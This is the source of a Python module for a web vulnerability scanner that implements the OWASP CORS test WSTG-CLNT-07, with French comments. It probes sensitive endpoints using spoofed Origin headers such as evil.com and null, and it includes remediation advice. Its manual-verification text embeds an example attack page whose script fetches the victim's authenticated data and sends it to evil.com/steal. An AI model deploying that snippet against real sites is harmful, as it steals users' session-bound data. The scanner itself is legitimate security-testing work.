# modules/clnt/clnt_07.py
"""
WSTG-CLNT-07: Testing Cross Origin Resource Sharing (CORS)
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
import asyncio
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_CLNT_07(BaseModule):
    """
    Module de test CORS (Cross-Origin Resource Sharing)
    Détecte les configurations CORS trop permissives
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Testing Cross Origin Resource Sharing (CORS)"
        self.wstg_id = "WSTG-CLNT-07"
        self.description = "Test CORS configuration for security issues"

        # Origines de test
        self.test_origins = [
        'https://evil.com',
        'http://evil.com',
        'null',
        'https://' + self._extract_domain(self.target).replace('.', '-evil.com'),
        'https://' + self._extract_domain(self.target) + '.evil.com',
        'https://evil' + self._extract_domain(self.target),
        'file://',
        'http://localhost',
        'http://127.0.0.1',
        'https://evil.com@' + self._extract_domain(self.target)
        ]

        # Endpoints sensibles
        self.sensitive_endpoints = [
        '/api',
        '/api/user',
        '/api/profile',
        '/api/data',
        '/rest',
        '/auth',
        '/oauth',
        '/token'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Test de la configuration CORS
        """
        self.logger.info(f" Scan CORS sur {self.target}")

        try:
            # 1. Tester la configuration CORS sur la page principale
            await self._test_cors_config(self.target)

            # 2. Tester les endpoints sensibles
            for endpoint in self.sensitive_endpoints:
                url = urllib.parse.urljoin(self.target, endpoint)
                await self._test_cors_config(url)

            # 3. Vérifier les en-têtes CORS
            await self._check_cors_headers()

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Extraction de données via CORS
        """
        self.logger.info(f" Exploitation CORS sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            if vuln.category == 'cors_misconfiguration':
                # Tenter d'extraire des données
                data = await self._attempt_cors_exfiltration(vuln)

                if data:
                    vuln.confirmed = True
                    vuln.severity = Severity.CRITICAL
                    vuln.cvss = 8.5
                    vuln.manual_check = self._get_manual_verification(vuln)
                    confirmed.append(vuln)

        return confirmed

    async def _test_cors_config(self, url: str):
        """
        Teste la configuration CORS pour une URL
        """
        for origin in self.test_origins:
            try:
                headers = {'Origin': origin}
                response, status, response_headers = await asyncio.wait_for(self.http.get(url, headers=headers), timeout=5)

                # Analyser les en-têtes CORS
                cors_headers = self._analyze_cors_headers(response_headers, origin)

                if cors_headers['vulnerable']:
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-CORS-{len(self.vulnerabilities)+1}",
                    name="CORS Misconfiguration",
                    description=f"Permissive CORS configuration for origin: {origin}",
                    severity=Severity.HIGH,
                    cvss=7.5,
                    url=url,
                    category='cors_misconfiguration',
                    origin=origin,
                    headers=cors_headers,
                    evidence=f"ACAO: {cors_headers.get('ACAO', 'none')}, ACAC: {cors_headers.get('ACAC', 'none')}",
                    solution=self._get_cors_solution(),
                    references=[
                    "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client_Side_Testing/07-Testing_Cross_Origin_Resource_Sharing"
                    ]
                    )
                    self.vulnerabilities.append(vuln)

            except Exception as e:
                continue

    def _analyze_cors_headers(self, headers: Dict, origin: str) -> Dict:
        """
        Analyse les en-têtes CORS
        """
        result = {
        'vulnerable': False,
        'issues': []
        }

        # Access-Control-Allow-Origin
        acao = headers.get('access-control-allow-origin', '')
        if acao:
            result['ACAO'] = acao

            if acao == '*':
                result['vulnerable'] = True
                result['issues'].append("ACAO: * (any origin allowed)")
            elif acao == origin:
                result['vulnerable'] = True
                result['issues'].append(f"ACAO reflects origin ({origin})")
        if acao == 'null':
            result['vulnerable'] = True
            result['issues'].append("ACAO: null (dangerous)")

        # Access-Control-Allow-Credentials
        acac = headers.get('access-control-allow-credentials', '')
        if acac == 'true':
            result['ACAC'] = 'true'
            if acao == '*':
                result['vulnerable'] = True
                result['issues'].append("ACAO: * with ACAC: true (critical)")
            elif acao:
                result['issues'].append("Credentials allowed")

        return result

    async def _check_cors_headers(self):
        """
        Vérifie les en-têtes CORS sur les réponses
        """
        try:
            response, status, headers = await asyncio.wait_for(self.http.get(self.target), timeout=5)

            cors_headers = [h for h in headers.keys() if 'access-control' in h.lower()]

            if not cors_headers:
                vuln = Vulnerability(
                id=f"{self.wstg_id}-NOCORS-{len(self.vulnerabilities)+1}",
                name="No CORS Headers",
                description="No CORS headers present - assuming same-origin policy",
                severity=Severity.INFO,
                cvss=0.0,
                url=self.target,
                category='cors_info',
                evidence="No Access-Control-* headers found",
                solution="Consider if CORS is needed",
                references=[]
                )
                self.vulnerabilities.append(vuln)

        except Exception as e:
            pass

    async def _attempt_cors_exfiltration(self, vuln: Vulnerability) -> Optional[str]:
        """
        Tente d'exfiltrer des données via CORS
        """
        # Simulation d'une attaque CORS
        # Dans un vrai test, on créerait une page malveillante
        return None

    def _extract_domain(self, url: str) -> str:
        """
        Extrait le domaine de l'URL
        """
        from urllib.parse import urlparse
        parsed = urlparse(url)
        domain = parsed.netloc or parsed.path
        if ':' in domain:
            domain = domain.split(':')[0]
        return domain

    def _get_cors_solution(self) -> str:
        """
        Retourne la solution pour les configurations CORS
        """
        return """
        Pour sécuriser CORS:

        1. Limiter les origines autorisées:
        - Éviter ACAO: * (wildcard)
        - Utiliser une liste blanche de domaines de confiance
        - Ne pas refléter l'origine automatiquement

        2. Gérer les credentials:
        - Si ACAC: true, ne pas utiliser ACAO: *
        - Ne pas autoriser les credentials pour les origines non fiables

        3. Validation des origines:
        - Vérifier que l'origine correspond à un format valide
        - Éviter les correspondances partielles (.evil.com accepté?)

        4. Configuration spécifique:
        - Ne permettre CORS que pour les endpoints qui en ont besoin
        - Utiliser des en-têtes Vary: Origin pour le cache

        5. Tests:
        - Tester avec différentes origines (null, file://, sous-domaines)
        - Vérifier les réponses préflight OPTIONS
        """

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': "Vérification manuelle - CORS",
        'steps': [
        f"1. Testez avec différentes origines:",
        f" curl -H 'Origin: https://evil.com' -I {vuln.url}",
        f" curl -H 'Origin: null' -I {vuln.url}",
        "2. Vérifiez les en-têtes retournés",
        "3. Si ACAO reflète l'origine ou est '*', la configuration est permissive",
        "4. Testez avec ACAC: true et ACAO: * (critique)"
        ],
        'tools': f"""
        # Test avec origin evil.com
        curl -H "Origin: https://evil.com" -I {vuln.url} | grep -i access-control

        # Test avec null
        curl -H "Origin: null" -I {vuln.url} | grep -i access-control

        # Test préflight OPTIONS
        curl -X OPTIONS -H "Origin: https://evil.com" -H "Access-Control-Request-Method: GET" -I {vuln.url}

        # Exemple d'attaque (page malveillante)
        <html>
        <script>
        fetch('{vuln.url}', {{credentials:'include'}}).then(r=>r.text()).then(d=>fetch('http://evil.com/steal?data='+encodeURIComponent(d)))
        </script>
        </html>
        """
        }
